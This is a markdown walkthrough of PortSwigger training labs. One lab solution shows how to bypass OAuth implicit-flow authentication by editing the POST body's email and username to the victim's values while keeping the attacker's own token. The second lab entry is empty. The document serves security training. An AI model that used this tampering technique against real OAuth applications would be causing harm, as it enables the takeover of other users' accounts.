<details>
<summary>

### Apprentice [lab](https://portswigger.net/web-security/oauth/lab-oauth-authentication-bypass-via-oauth-implicit-flow):<br>Authentication bypass via OAuth implicit flow

</summary>

***This lab uses an [OAuth](https://portswigger.net/web-security/oauth) service to allow users to log in with their social media account. Flawed validation by the client application makes it possible for an attacker to log in to other users' accounts without knowing their password.<br>To solve the lab, log in to Carlos's account. His email address is `carlos@carlos-montoya.net`.<br>You can log in with your own social media account using the following credentials: `wiener:peter`.***

- Solution

    1. Click on *My account*. Notice `Connection: keep-alive` header is needed.
    2. Switch on using HTTP/1 protocol.
    3. Study the *requests* made, after you log in as `wiener:peter`.
    4. Modify the `POST` *request* made.
        - from
        ```json
        {
            "email": "wiener@hotdog.com",
            "token": "qDqwIzbwJZ1uu2KnQNpoMyp5gUtTiRib5g0w-4W-T7j",
            "username": "wiener"
        }
        ```
        - to
        ```json
        {
            "email": "carlos@carlos-montoya.net",
            "token": "qDqwIzbwJZ1uu2KnQNpoMyp5gUtTiRib5g0w-4W-T7j",
            "username": "carlos"
        }
        ```
    5. Lab is solved.

> NOTE:<br>
> Burp switches protocols automatically.

</details>

<details>
<summary>

### Practitioner [lab](https://portswigger.net/web-security/oauth/openid/lab-oauth-ssrf-via-openid-dynamic-client-registration):<br>SSRF via OpenID dynamic client registration (Pro)

</summary>

******

</details>
